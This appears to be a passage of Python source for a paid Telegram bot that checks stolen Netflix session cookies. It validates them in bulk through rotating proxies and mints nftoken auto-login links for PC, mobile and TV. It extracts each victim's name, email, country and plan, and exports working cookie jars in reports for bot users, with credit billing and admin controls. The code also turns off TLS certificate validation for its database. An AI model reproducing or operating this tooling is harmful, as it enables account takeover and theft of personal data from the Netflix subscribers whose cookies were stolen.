                r'"maxExtraMembers"\s*:\s*"?(\d+)"?',
                r'"extraMemberLimit"\s*:\s*"?(\d+)"?',
                r'"extraMemberSlotCount"\s*:\s*"?(\d+)"?',
                r'"extraMemberSlots"\s*:\s*"?(\d+)"?',
            ])
            if extra_member_slots is None and max_em is not None:
                try:
                    if used_slots is not None:
                        extra_member_slots = str(max(0, int(max_em) - int(used_slots)))
                    else:
                        # max alone is capacity, not "remaining" — only use if no better signal
                        extra_member_slots = None
                except Exception:
                    extra_member_slots = None

            # Extra Members Yes only when account actually has extra members in use
            # Extra Member Slots = remaining available slots (0 = none left / none found)
            extra_members = False
            try:
                if used_slots is not None and int(used_slots) > 0:
                    extra_members = True
            except Exception:
                pass
            # do not set Yes from showExtraMemberSection / remaining slots alone

            if extra_member_slots is None:
                extra_member_slots = "0"

            # sensible defaults when Netflix omits keys but membership is clear
            if membership == "CURRENT_MEMBER":
                if playback_allowed is None and on_hold is not True:
                    playback_allowed = True
                if paused is None and on_hold is not True:
                    paused = False
                if pending_pause is None:
                    pending_pause = False
                if free_trial is None:
                    free_trial = False
                if household_active is None:
                    household_active = True if on_hold is not True else False
                if account_owner is None:
                    account_owner = True
            if on_hold is None:
                on_hold = False
            if profiles == "?" and membership == "CURRENT_MEMBER":
                profiles = "1"

            pc_link = None
            mobile_link = None
            minted_token = None
            tv_link = None
            mint_error = None
            try:
                minted = mint_nftoken(cookies)
                minted_token = minted
                pc_link = "https://netflix.com/?nftoken=" + minted
                mobile_link = "https://netflix.com/unsupported?nftoken=" + minted
                tv_link = "https://netflix.com/tv2?nftoken=" + minted
                ok_login, verify_info = verify_nftoken_login(minted)
                if not ok_login:
                    mint_error = "token minted but browser session not accepted ({})".format(verify_info)
            except Exception as exc:
                mint_error = str(exc)

            return {
                "status": "working",
                "membership": membership,
                "plan": plan,
                "video_quality": video_quality,
                "max_streams": max_streams,
                "name": name,
                "email": email,
                "country": country,
                "member_since": member_since,
                "extra_members": extra_members,
                "profiles": profiles,
                "household_active": household_active,
                "playback_allowed": playback_allowed,
                "has_service": has_service,
                "paused": paused,
                "pending_pause": pending_pause,
                "on_hold": on_hold,
                "account_owner": account_owner,
                "extra_member_slots": extra_member_slots,
                "ads_plan": ads_plan,
                "free_trial": free_trial,
                "partner_billed": partner_billed,
                "password_status": password_status,
                "credits_remaining": credits_remaining,
                "token": minted_token,
                "pc_link": pc_link,
                "mobile_link": mobile_link,
                "tv_link": tv_link,
                "mint_error": mint_error,
                "cookies": cookies,
                "message": "OK",
            }

        except (RequestException, ConnectionError, RemoteDisconnected):
            next_proxy = get_next_proxy()
            if next_proxy:
                session.proxies.update({"http": next_proxy, "https": next_proxy})
            time.sleep(1)
            continue

    return {"status": "error", "message": "Failed after {} retries".format(MAX_RETRIES)}



def _yn(v):
    if v is True:
        return "Yes"
    if v is False:
        return "No"
    if v is None:
        return "—"
    return str(v)


def format_report(result):
    """Single-check Telegram HTML card."""
    token = result.get("token") or ""
    pc = result.get("pc_link") or (("https://netflix.com/?nftoken=" + token) if token else "")
    mobile = result.get("mobile_link") or (("https://netflix.com/unsupported?nftoken=" + token) if token else "")
    ios = result.get("tv_link") or (("https://netflix.com/tv2?nftoken=" + token) if token else "")

    body = []
    if token:
        body.append("🔗 " + h_bold("PC") + "     · " + h_link("Open login", pc))
        body.append("📱 " + h_bold("Mobile") + " · " + h_link("Open login", mobile))
        body.append("📺 " + h_bold("TV") + "     · " + h_link("Open login", ios))
        note = result.get("mint_error")
        if note and "browser session not accepted" in str(note):
            body.append("")
            body.append("⚠️ " + h_i("Links minted; Netflix may not set a browser session."))
    else:
        err = result.get("mint_error") or "no token"
        body.append("❌ Login links failed: " + h_code(err))

    body.append("")
    body.append(h_bold("📊 Status"))
    body.append("· Membership     " + h_code(result.get("membership") or "UNKNOWN"))
    body.append("· Household      " + h_code(_yn(result.get("household_active"))))
    body.append("· Playback       " + h_code(_yn(result.get("playback_allowed"))))
    body.append("· Has Service    " + h_code(_yn(result.get("has_service"))))
    body.append("· Paused         " + h_code(_yn(result.get("paused"))))
    body.append("· Pending Pause  " + h_code(_yn(result.get("pending_pause"))))
    body.append("· On Hold        " + h_code(_yn(result.get("on_hold"))))
    body.append("· Plan           " + h_code(result.get("plan") or "Unknown"))
    body.append("· Video Quality  " + h_code(result.get("video_quality") or "Unknown"))
    body.append(
        "· Max Streams    "
        + h_code(
            str(result.get("max_streams") if result.get("max_streams") is not None else "—")
        )
    )
    body.append("")
    body.append(h_bold("👤 Profile"))
    body.append("· Name           " + h_code(result.get("name") or "—"))
    body.append("· Email          " + h_code(result.get("email") or "—"))
    body.append("· Country        " + h_code(result.get("country") or "—"))
    body.append("· Member Since   " + h_code(result.get("member_since") or "—"))
    body.append("· Account Owner  " + h_code(_yn(result.get("account_owner"))))
    body.append("· Extra Members  " + h_code(_yn(result.get("extra_members"))))
    body.append(
        "· Extra Slots    "
        + h_code(
            str(
                result.get("extra_member_slots")
                if result.get("extra_member_slots") is not None
                else "—"
            )
        )
    )
    body.append(
        "· Profiles       "
        + h_code(str(result.get("profiles") if result.get("profiles") is not None else "—"))
    )
    body.append("· Ads Plan       " + h_code(_yn(result.get("ads_plan"))))
    body.append("· Free Trial     " + h_code(_yn(result.get("free_trial"))))
    body.append("· Partner Billed " + h_code(_yn(result.get("partner_billed"))))
    body.append("· Password       " + h_code(result.get("password_status") or "—"))

    footer = None
    if result.get("credits_remaining") is not None:
        footer = "Credits remaining: {}".format(result.get("credits_remaining"))
    return premium_ok("Cookie is Valid", body, footer=footer)


def format_bulk_block(result, source="batch"):
    """One account block for bulk report file (working only)."""
    def yn(v):
        if v is True:
            return "Yes"
        if v is False:
            return "No"
        if v is None:
            return "?"
        return str(v)

    ts = datetime.now(timezone.utc).isoformat()
    token = result.get("token") or ""
    pc = result.get("pc_link") or (("https://netflix.com/?nftoken=" + token) if token else "")
    mobile = result.get("mobile_link") or (("https://netflix.com/unsupported?nftoken=" + token) if token else "")
    ios = result.get("tv_link") or (("https://netflix.com/tv2?nftoken=" + token) if token else "")
    status = "SUCCESS" if result.get("status") == "working" else str(result.get("status") or "FAIL").upper()

    lines = []
    lines.append("══════════════════════════════════════════════════")
    lines.append("🍿 Netflix Cookie Check Report")
    lines.append("═══════════════════════════════════")
    lines.append("✅ Status      : " + status)
    lines.append("📥 Source      : " + source)
    lines.append("📅 Timestamp   : " + ts)
    if token:
        lines.append("🔗 PC Login    : " + pc)
        lines.append("🔗 Mobile Login: " + mobile)
        lines.append("🔗 TV Login   : " + ios)
    else:
        lines.append("❌ Login links : " + str(result.get("mint_error") or "none"))
    lines.append("📊 Account Details")
    lines.append("──────────────────────")
    lines.append("⚡ Status")
    lines.append("  📋 Membership: " + str(result.get("membership") or "UNKNOWN"))
    lines.append("  🏠 Household Active: " + yn(result.get("household_active")))
    lines.append("  ▶️ Playback Allowed: " + yn(result.get("playback_allowed")))
    lines.append("  🟢 Has Service: " + yn(result.get("has_service")))
    lines.append("  ⏸️ Paused: " + yn(result.get("paused")))
    lines.append("  ⏳ Pending Pause: " + yn(result.get("pending_pause")))
    lines.append("  🛑 On Hold: " + yn(result.get("on_hold")))
    lines.append("  📺 Plan: " + str(result.get("plan") or "Unknown"))
    lines.append("  🖥️ Video Quality: " + str(result.get("video_quality") or "Unknown"))
    lines.append("  📡 Max Streams: " + str(result.get("max_streams") if result.get("max_streams") is not None else "?"))
    lines.append("👤 Profile / Plan")
    lines.append("👤 Name: " + str(result.get("name") or "?"))
    lines.append("  📧 Email: " + str(result.get("email") or "?"))
    lines.append("  🌍 Country: " + str(result.get("country") or "?"))
    lines.append("  🗓️ Member Since: " + str(result.get("member_since") or "?"))
    lines.append("  👑 Account Owner: " + yn(result.get("account_owner")))
    lines.append("  👥 Extra Members: " + yn(result.get("extra_members")))
    lines.append("  ➕ Extra Member Slots: " + str(result.get("extra_member_slots") if result.get("extra_member_slots") is not None else "?"))
    lines.append("  🎭 Profiles: " + str(result.get("profiles") if result.get("profiles") is not None else "?"))
    lines.append("  📣 Ads Plan: " + yn(result.get("ads_plan")))
    lines.append("  🎁 Free Trial: " + yn(result.get("free_trial")))
    lines.append("  🤝 Partner Billed: " + yn(result.get("partner_billed")))
    lines.append("  🔑 Password Status: " + str(result.get("password_status") or "?"))
    lines.append("🍪 Cookie (Netscape Format)")
    lines.append("───────────────────────────────────")
    jar = cookies_to_netscape(result.get("cookies") or [])
    lines.append(jar.rstrip())
    lines.append("")
    return "\n".join(lines)


def split_cookie_bundles(raw):
    """Split multi-cookie paste/file into list of cookie-list bundles."""
    if isinstance(raw, (bytes, bytearray)):
        raw = raw.decode("utf-8", errors="ignore")
    text = str(raw).replace("\r\n", "\n").replace("\r", "\n")

    # HIT / Token Results reports: one NetflixId per HIT block
    # Example lines: "• Cookie: NetflixId=..." or "Cookie: NetflixId=..."
    hit_pattern = re.compile(
        r"(?:^|[•\-\*\s])Cookie\s*:\s*NetflixId=([^\s;\n\r]+)",
        flags=re.IGNORECASE | re.MULTILINE,
    )
    hit_vals = hit_pattern.findall(text)
    if not hit_vals:
        # also catch bare "NetflixId=..." repeated many times in report dumps
        # but only when the file looks like a results report
        if re.search(r"(?i)HIT\s*#|Token Results|Phone Login|PC Login", text):
            hit_vals = re.findall(
                r"(?:^|[;\s\n•\-\*])NetflixId=([^\s;\n\r]+)",
                text,
                flags=re.IGNORECASE,
            )
    if hit_vals:
        bundles = []
        seen = set()
        for val in hit_vals:
            val = val.strip().strip('"').strip("'").rstrip(".,)|")
            if not val or val in seen:
                continue
            seen.add(val)
            bundles.append([_cookie_obj("NetflixId", val)])
        if bundles:
            return bundles

    # Prefer splitting on repeated Netscape headers
    parts = re.split(r'(?m)(?=^# Netscape HTTP Cookie File)', text)
    parts = [p.strip() for p in parts if p.strip()]
    bundles = []
    if len(parts) > 1:
        for part in parts:
            c = load_cookies(part)
            if c:
                bundles.append(c)
        if bundles:
            return bundles

    # Split Netscape by each NetflixId line into its own bundle
    lines = text.split("\n")
    current = []
    found_any = False
    for line in lines:
        stripped = line.strip()
        is_nf = False
        if "\t" in line or re.search(r"\sNetflixId\s", " " + line):
            fields = line.split("\t") if "\t" in line else line.split()
            if len(fields) >= 7 and fields[5] == "NetflixId":
                is_nf = True
            elif len(fields) >= 6 and fields[-2] == "NetflixId":
                is_nf = True
        if re.match(r"^(?:Cookie\s*:\s*)?NetflixId=", stripped, flags=re.IGNORECASE):
            is_nf = True
        if is_nf and current:
            c = load_cookies("\n".join(current))
            if c:
                bundles.append(c)
                found_any = True
            current = [line]
        else:
            current.append(line)
    if current:
        c = load_cookies("\n".join(current))
        if c:
            bundles.append(c)
            found_any = True
    if found_any and len(bundles) > 1:
        return bundles

    # single
    c = load_cookies(text)
    return [c] if c else []


def reply_result(status_msg, result, update, context):
    try:
        st = (result or {}).get("status")
        bump_user_stats(update.effective_user.id, status=st)
        touch_user(update, action="check_"+str(st or "unknown"))
    except Exception:
        pass
    if result["status"] == "working":
        try:
            tg_edit(status_msg, format_report(result))
        except Exception:
            status_msg.edit_text(format_report(result), parse_mode=PARSE_HTML, disable_web_page_preview=True)
        return
    if result["status"] == "expired":
        msg = premium_warn(
            "Cookie Expired",
            [
                "Reason · " + h_code(result.get("message") or "redirected / login required"),
                "",
                h_i("This cookie no longer grants access."),
            ],
        )
        try:
            tg_edit(status_msg, msg)
        except Exception:
            status_msg.edit_text(msg, parse_mode=PARSE_HTML)
        return
    msg = premium_err(
        "Check Failed",
        [
            "Detail · " + h_code(result.get("message") or "unknown error"),
            "",
            h_i("Retry with a fresh cookie export."),
        ],
    )
    try:
        tg_edit(status_msg, msg)
    except Exception:
        status_msg.edit_text(msg, parse_mode=PARSE_HTML)



def _mongo_db():
    global _MONGO_CLIENT
    if not MONGO_URI:
        raise RuntimeError("MONGO_URI env var missing")
    if _MONGO_CLIENT is None:
        # tlsAllowInvalidCertificates: local Windows clock skew / corporate MITM
        # often throws "certificate is not yet valid" against Atlas.
        kwargs = {
            "serverSelectionTimeoutMS": 12000,
            "connectTimeoutMS": 12000,
            "socketTimeoutMS": 20000,
            "tls": True,
            "tlsAllowInvalidCertificates": True,
            "retryWrites": True,
        }
        try:
            _MONGO_CLIENT = MongoClient(MONGO_URI, **kwargs)
            _MONGO_CLIENT.admin.command("ping")
        except TypeError:
            # very old pymongo: drop unknown kwargs
            kwargs.pop("tlsAllowInvalidCertificates", None)
            kwargs.pop("tls", None)
            kwargs["ssl"] = True
            kwargs["ssl_cert_reqs"] = 0  # ssl.CERT_NONE
            _MONGO_CLIENT = MongoClient(MONGO_URI, **kwargs)
            _MONGO_CLIENT.admin.command("ping")
    return _MONGO_CLIENT[MONGO_DB]


def _credits_col():
    global _CREDITS_COL
    if _CREDITS_COL is not None:
        return _CREDITS_COL
    col = _mongo_db()["credits"]
    col.create_index("user_id", unique=True)
    _CREDITS_COL = col
    return col


def _users_col():
    global _USERS_COL
    if _USERS_COL is not None:
        return _USERS_COL
    col = _mongo_db()["users"]
    col.create_index("user_id", unique=True)
    _USERS_COL = col
    return col


def _activity_col():
    global _ACTIVITY_COL
    if _ACTIVITY_COL is not None:
        return _ACTIVITY_COL
    col = _mongo_db()["activity"]
    col.create_index([("user_id", 1), ("ts", -1)])
    col.create_index("ts")
    _ACTIVITY_COL = col
    return col


def _now_iso():
    return datetime.now(timezone.utc).isoformat()


def touch_user(update, action=None, extra=None):
    """Upsert full telegram user profile + optional activity row."""
    try:
        u = update.effective_user
        if u is None:
            return
        uid = int(u.id)
        chat = update.effective_chat
        now = _now_iso()
        profile = {
            "user_id": uid,
            "username": u.username or "",
            "first_name": u.first_name or "",
            "last_name": u.last_name or "",
            "language_code": getattr(u, "language_code", None) or "",
            "is_bot": bool(getattr(u, "is_bot", False)),
            "is_admin": is_admin(uid),
            "chat_id": int(chat.id) if chat is not None else uid,
            "last_seen": now,
            "last_action": action or "touch",
        }
        if extra and isinstance(extra, dict):
            profile.update(extra)
        _users_col().update_one(
            {"user_id": uid},
            {
                "$set": profile,
                "$setOnInsert": {
                    "created_at": now,
                    "checks_total": 0,
                    "checks_ok": 0,
                    "checks_expired": 0,
                    "checks_error": 0,
                    "credits_spent": 0,
                },
            },
            upsert=True,
        )
        if action:
            row = {
                "user_id": uid,
                "username": u.username or "",
                "action": action,
                "ts": now,
            }
            if extra and isinstance(extra, dict):
                row["extra"] = extra
            _activity_col().insert_one(row)
    except Exception:
        pass


def bump_user_stats(user_id, status=None, spent=0):
    try:
        uid = int(user_id)
        inc = {}
        if spent:
            inc["credits_spent"] = int(spent)
        if status == "working":
            inc["checks_total"] = 1
            inc["checks_ok"] = 1
        elif status == "expired":
            inc["checks_total"] = 1
            inc["checks_expired"] = 1
        elif status in ("error", "duplicate"):
            inc["checks_total"] = 1
            inc["checks_error"] = 1
        elif status is None and spent:
            pass
        else:
            if status:
                inc["checks_total"] = 1
        if not inc:
            return
        _users_col().update_one(
            {"user_id": uid},
            {"$inc": inc, "$set": {"last_seen": _now_iso()}},
            upsert=True,
        )
    except Exception:
        pass


def get_credits(user_id):
    try:
        doc = _credits_col().find_one({"user_id": int(user_id)})
        if not doc:
            return 0
        return int(doc.get("balance") or 0)
    except Exception:
        return 0


def add_credits(user_id, amount):
    amount = int(amount)
    col = _credits_col()
    doc = col.find_one_and_update(
        {"user_id": int(user_id)},
        {
            "$inc": {"balance": amount},
            "$set": {"updated_at": _now_iso()},
            "$setOnInsert": {"user_id": int(user_id), "created_at": _now_iso()},
        },
        upsert=True,
        return_document=ReturnDocument.AFTER,
    )
    bal = int((doc or {}).get("balance") or 0)
    if bal < 0:
        col.update_one({"user_id": int(user_id)}, {"$set": {"balance": 0, "updated_at": _now_iso()}})
        return 0
    return bal


def set_credits(user_id, amount):
    amount = max(0, int(amount))
    _credits_col().update_one(
        {"user_id": int(user_id)},
        {
            "$set": {
                "user_id": int(user_id),
                "balance": amount,
                "updated_at": _now_iso(),
            },
            "$setOnInsert": {"created_at": _now_iso()},
        },
        upsert=True,
    )
    return amount


def take_credit(user_id):
    """Deduct 1 credit. Admins free. Returns (ok, balance_after)."""
    if is_admin(user_id):
        return True, get_credits(user_id)
    try:
        doc = _credits_col().find_one_and_update(
            {"user_id": int(user_id), "balance": {"$gte": 1}},
            {"$inc": {"balance": -1}, "$set": {"updated_at": _now_iso()}},
            return_document=ReturnDocument.AFTER,
        )
    except Exception:
        return False, 0
    if not doc:
        return False, get_credits(user_id)
    try:
        bump_user_stats(user_id, spent=1)
    except Exception:
        pass
    return True, int(doc.get("balance") or 0)


def is_admin(user_id):
    try:
        return int(user_id) in ADMIN_IDS
    except Exception:
        return False



def main_keyboard(user_id=None):
    """Reply keyboard with Bot API 9.4 styles. Start on top row."""
    # primary=blue, success=green, danger=red
    # Unicode emojis in text (work for all). icon_custom_emoji_id needs Premium + real IDs.
    rows = [
        [{"text": "🏠 Start", "style": "success"}],
        [
            {"text": "✅ Single Check", "style": "success"},
            {"text": "📦 Bulk Check", "style": "primary"},
        ],
        [
            {"text": "❌ Cancel Bulk", "style": "danger"},
            {"text": "💳 My Credits", "style": "primary"},
        ],
        [
            {"text": "📊 Status", "style": "primary"},
            {"text": "ℹ️ Help", "style": "primary"},
        ],
    ]
    if user_id is not None and is_admin(user_id):
        rows.append(
            [
                {"text": "🎁 Grant", "style": "success"},
                {"text": "⚙️ Set Credits", "style": "primary"},
                {"text": "👤 User Credits", "style": "primary"},
            ]
        )
        rows.append(
            [
                {"text": "📡 Live Bulks", "style": "danger"},
            ]
        )
    return {
        "keyboard": rows,
        "resize_keyboard": True,
        "one_time_keyboard": False,
    }


def get_mode(user_id):
    return USER_MODE.get(user_id)  # None = idle, must pick /chk or /bulk


def start(update, context):
    uid = update.effective_user.id
    touch_user(update, action="start")
    USER_MODE[uid] = None
    bal = get_credits(uid)
    bal_s = "unlimited (admin)" if is_admin(uid) else str(bal)
    body = [
        "💳 Credits · " + h_code(bal_s),
        "",
        h_bold("How to use"),
        "1. Tap " + h_bold("Single Check") + " or " + h_bold("Bulk Check"),
        "2. Send cookie text / .txt / .zip",
        "3. Get live status + polished report",
        "",
        "· 1 credit = 1 cookie",
        "· Idle sends without a mode are ignored",
        "· Bulk queues; only one runs at a time",
        "· Cancel stops only your bulk",
    ]
    if is_admin(uid):
        body.extend(
            [
                "",
                h_bold("Admin"),
                "· Grant / Set Credits / User Credits",
                "· Live Bulks · " + h_code("/forcecancel <user_id>"),
            ]
        )
    tg_reply(
        update,
        premium_info("Netflix Cookie Checker", body, footer="Sharp. Clean. Live."),
        reply_markup=main_keyboard(uid),
    )


def cmd_chk(update, context):
    uid = update.effective_user.id
    touch_user(update, action="mode_chk")
    USER_MODE[uid] = "chk"
    bal = get_credits(uid)
    bal_s = "unlimited (admin)" if is_admin(uid) else str(bal)
    tg_reply(
        update,
        premium_info(
            "Single Check armed",
            [
                "Mode · " + h_bold("Single"),
                "Credits · " + h_code(bal_s),
                "",
                "Send one cookie file or paste Netscape / NetflixId text.",
            ],
        ),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def cmd_bulk(update, context):
    uid = update.effective_user.id
    touch_user(update, action="mode_bulk")
    USER_MODE[uid] = "bulk"
    bal = get_credits(uid)
    bal_s = "unlimited (admin)" if is_admin(uid) else str(bal)
    tg_reply(
        update,
        premium_info(
            "Bulk Check armed",
            [
                "Mode · " + h_bold("Bulk"),
                "Credits · " + h_code(bal_s),
                "",
                "Send file / zip / multi-cookie paste.",
                "1 credit per cookie checked.",
                "Live progress bar · working-only .txt report.",
            ],
        ),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def status(update, context):
    uid = update.effective_user.id
    bal = get_credits(uid)
    bal_s = "unlimited (admin)" if is_admin(uid) else str(bal)
    with BULK_LOCK:
        running = BULK_RUNNING
        qlen = len(BULK_QUEUE)
    tg_reply(
        update,
        premium_info(
            "System status",
            [
                "Mode · " + h_code(get_mode(uid) or "idle"),
                "Credits · " + h_code(bal_s),
                "Proxies · " + h_code(str(len(VALID_PROXIES))),
                "Bulk · " + h_code("running" if running else "idle"),
                "Queue · " + h_code(str(qlen)),
            ],
        ),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def cmd_credits(update, context):
    uid = update.effective_user.id
    args = context.args if context.args else []
    if args and is_admin(uid):
        try:
            target = int(args[0])
        except Exception:
            tg_reply(update, premium_err("Usage", [h_code("/credits <user_id>")]))
            return
        tg_reply(
            update,
            premium_info(
                "User credits",
                ["User · " + h_code(str(target)), "Balance · " + h_code(str(get_credits(target)))],
            ),
        )
        return
    bal = get_credits(uid)
    bal_s = "unlimited (admin)" if is_admin(uid) else str(bal)
    tg_reply(
        update,
        premium_info("Your credits", ["Balance · " + h_code(bal_s)]),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def cmd_grant(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This command is restricted."]))
        return
    args = context.args if context.args else []
    if len(args) < 2:
        tg_reply(
            update,
            premium_info(
                "Grant credits",
                [
                    h_code("/grant <user_id> <amount>"),
                    h_code("/setcredits <user_id> <amount>"),
                ],
            ),
        )
        return
    try:
        target = int(args[0])
        amount = int(args[1])
    except Exception:
        tg_reply(update, premium_err("Invalid input", ["user_id and amount must be integers."]))
        return
    touch_user(update, action="grant", extra={"target": target, "amount": amount})
    new_bal = add_credits(target, amount)
    tg_reply(
        update,
        premium_ok(
            "Credits granted",
            [
                "User · " + h_code(str(target)),
                "Added · " + h_code(str(amount)),
                "New balance · " + h_code(str(new_bal)),
            ],
        ),
    )
    try:
        tg_send(
            context.bot,
            target,
            premium_ok(
                "Credits received",
                ["Added · " + h_code(str(amount)), "Balance · " + h_code(str(new_bal))],
            ),
        )
    except Exception:
        pass


def cmd_setcredits(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This command is restricted."]))
        return
    args = context.args if context.args else []
    if len(args) < 2:
        tg_reply(update, premium_info("Set credits", [h_code("/setcredits <user_id> <amount>")]))
        return
    try:
        target = int(args[0])
        amount = int(args[1])
    except Exception:
        tg_reply(update, premium_err("Invalid input", ["user_id and amount must be integers."]))
        return
    touch_user(update, action="setcredits", extra={"target": target, "amount": amount})
    new_bal = set_credits(target, amount)
    tg_reply(
        update,
        premium_ok(
            "Credits set",
            ["User · " + h_code(str(target)), "Balance · " + h_code(str(new_bal))],
        ),
    )


def run_single(update, context, data):
    uid = update.effective_user.id
    ok, bal = take_credit(uid)
    if not ok:
        tg_reply(
            update,
            premium_err(
                "Not enough credits",
                [
                    "Need · " + h_code("1"),
                    "Balance · " + h_code(str(bal)),
                    "",
                    "Ask admin to " + h_code("/grant"),
                ],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return
    status_msg = tg_reply(
        update,
        premium_info(
            "Checking cookie",
            [
                "Status · " + h_bold("LIVE"),
                "Credits left · " + h_code("∞" if is_admin(uid) else str(bal)),
            ],
            footer="Hold on — validating + minting links…",
        ),
    )
    if isinstance(data, list):
        cookies = data
    else:
        cookies = load_cookies(data)
    if not cookies:
        if not is_admin(uid):
            add_credits(uid, 1)
        try:
            tg_edit(
                status_msg,
                premium_err(
                    "Parse failed",
                    [
                        "Could not read cookies from that text.",
                        "",
                        h_i("Credit refunded."),
                    ],
                ),
            )
        except Exception:
            pass
        return
    result = check_single_cookie(cookies)
    reply_result(status_msg, result, update, context)


def _notify_queue_positions():
    """Rewrite every waiting user's queue message so positions shift (3 -> 2 -> 1)."""
    with BULK_LOCK:
        snapshot = list(BULK_QUEUE)
    for i, item in enumerate(snapshot, 1):
        if not isinstance(item, (list, tuple)) or len(item) < 5:
            continue
        qbot, qchat = item[0], item[1]
        qmid = item[4]
        if not qmid:
            continue
        try:
            qbot.edit_message_text(
                chat_id=qchat,
                message_id=qmid,
                text=premium_info(
                    "Queued bulk",
                    [
                        "Position · " + h_code(str(i)),
                        "Updates when a job ahead finishes.",
                        "Cancel · " + h_code("/cancel"),
                    ],
                ),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass


def _progress_text(done, total, valid, expired, errors, skipped, seconds, cancelled=False, thread_error=None, final=False):
    text = premium_progress(
        done, total, valid, expired, errors, seconds, cancelled=cancelled, final=final
    )
    if skipped:
        text += "\n⏭️ Skipped · " + h_code(str(skipped))
    if thread_error:
        text += "\n\n⚠️ " + h_code(str(thread_error)[:300])
    return text


def run_bulk_job(bot, chat_id, bundles, user_id):
    global BULK_RUNNING, BULK_ACTIVE_USER, BULK_ACTIVE_CHAT, BULK_ACTIVE_BOT
    global BULK_ACTIVE_START, BULK_ACTIVE_TOTAL
    total = len(bundles)
    working = 0
    expired = 0
    errors = 0
    skipped = 0
    blocks = []
    progress_id = None
    cancelled = False
    thread_error = None
    t0 = time.time()
    next_job = None
    with BULK_LOCK:
        BULK_ACTIVE_USER = user_id
        BULK_ACTIVE_CHAT = chat_id
        BULK_ACTIVE_BOT = bot
        BULK_ACTIVE_START = t0
        BULK_ACTIVE_TOTAL = total

    def elapsed():
        return time.time() - t0

    try:
        msg = tg_send(
            bot,
            chat_id,
            _progress_text(0, total, 0, 0, 0, 0, 0.0),
        )
        progress_id = msg.message_id
    except Exception as exc:
        progress_id = None
        print("[!] bulk progress send failed: {}".format(exc))

    def edit_progress(done, final=False):
        if not progress_id:
            return
        try:
            bot.edit_message_text(
                chat_id=chat_id,
                message_id=progress_id,
                text=_progress_text(
                    done,
                    total,
                    working,
                    expired,
                    errors,
                    skipped,
                    elapsed(),
                    cancelled=cancelled,
                    thread_error=thread_error,
                    final=final,
                ),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception as exc:
            print("[!] bulk progress edit: {}".format(exc))

    last_done = 0
    try:
        for idx, cookies in enumerate(bundles, 1):
            with BULK_LOCK:
                if user_id in BULK_CANCEL_USERS:
                    cancelled = True
                    break
            try:
                ok, bal = take_credit(user_id)
            except Exception as exc:
                errors += 1
                thread_error = "credit: {}".format(exc)
                break
            if not ok:
                skipped += total - idx + 1
                try:
                    tg_send(
                        bot,
                        chat_id,
                        premium_warn(
                            "Out of credits",
                            [
                                "Stopped at · " + h_code("{}/{}".format(idx - 1, total)),
                                "Balance · " + h_code("0"),
                                "Remaining cookies skipped.",
                            ],
                        ),
                    )
                except Exception:
                    pass
                break
            try:
                result = check_single_cookie(cookies)
                if not result.get("cookies"):
                    result["cookies"] = cookies
                st = result.get("status")
                if st == "working":
                    working += 1
                    blocks.append(format_bulk_block(result, source="batch"))
                elif st == "expired":
                    expired += 1
                else:
                    errors += 1
            except Exception as exc:
                errors += 1
                thread_error = str(exc)
                print("[!] bulk cookie error: {}".format(exc))
            last_done = idx
            edit_progress(idx)
    except Exception as exc:
        thread_error = str(exc)
        errors += 1
        print("[!] bulk thread error: {}".format(exc))

    taken = elapsed()
    edit_progress(last_done if cancelled else (working + expired + errors), final=True)

    if cancelled:
        try:
            tg_send(
                bot,
                chat_id,
                premium_warn(
                    "Bulk cancelled",
                    [
                        "Checked · " + h_code("{}/{}".format(last_done, total)),
                        "Valid · " + h_code(str(working)),
                        "Expired · " + h_code(str(expired)),
                        "Error · " + h_code(str(errors)),
                        "Time · " + h_code("{:.2f}s".format(taken)),
                    ],
                ),
            )
        except Exception:
            pass

    if blocks:
        header = (
            "Netflix Bulk Report\n"
            "Working: {} | Expired: {} | Error: {} | Skipped: {}\n"
            "Time Taken: {:.2f}s\n"
            "Generated: {}\n\n"
        ).format(
            working,
            expired,
            errors,
            skipped,
            taken,
            datetime.now(timezone.utc).isoformat(),
        )
        body = header + "\n".join(blocks)
        body = body.encode("utf-8", errors="surrogatepass").decode("utf-8", errors="replace")
        bio = io.BytesIO(body.encode("utf-8", errors="replace"))
        bio.name = "netflix_bulk_report.txt"
        caption = "Bulk done · working only: {}{} · {:.2f}s".format(
            working, " (cancelled)" if cancelled else "", taken
        )
        try:
            bot.send_document(chat_id=chat_id, document=bio, caption=caption)
        except Exception as exc:
            print("[!] bulk file send: {}".format(exc))
            try:
                tg_send(
                    bot,
                    chat_id,
                    premium_err("Report send failed", [h_code(str(exc)[:200])]),
                )
            except Exception:
                pass
    elif not cancelled:
        try:
            tg_send(
                bot,
                chat_id,
                premium_warn(
                    "Bulk finished",
                    [
                        "Working cookies · " + h_code("0"),
                        "Time · " + h_code("{:.2f}s".format(taken)),
                    ],
                ),
            )
        except Exception:
            pass

    try:
        with BULK_LOCK:
            BULK_RUNNING = False
            BULK_ACTIVE_USER = None
            BULK_ACTIVE_CHAT = None
            BULK_ACTIVE_BOT = None
            BULK_ACTIVE_START = None
            BULK_ACTIVE_TOTAL = 0
            BULK_CANCEL_USERS.discard(user_id)
            if BULK_QUEUE:
                next_job = BULK_QUEUE.pop(0)
                BULK_RUNNING = True
                BULK_ACTIVE_USER = next_job[3]
    except Exception as exc:
        print("[!] bulk queue advance failed: {}".format(exc))
        BULK_RUNNING = False
        BULK_ACTIVE_USER = None
        BULK_ACTIVE_CHAT = None
        BULK_ACTIVE_BOT = None
        BULK_ACTIVE_START = None
        BULK_ACTIVE_TOTAL = 0
        next_job = None
        BULK_CANCEL_USERS.discard(user_id)

    try:
        _notify_queue_positions()
    except Exception as exc:
        print("[!] queue notify failed: {}".format(exc))

    if next_job:
        nbot, nchat, nbundles, nuid = next_job[0], next_job[1], next_job[2], next_job[3]
        nmid = next_job[4] if len(next_job) >= 5 else None
        started_note = premium_info(
            "Queued bulk starting",
            ["Cookies · " + h_code(str(len(nbundles)))],
        )
        if nmid:
            try:
                nbot.edit_message_text(
                    chat_id=nchat,
                    message_id=nmid,
                    text=started_note,
                    parse_mode=PARSE_HTML,
                    disable_web_page_preview=True,
                )
            except Exception:
                try:
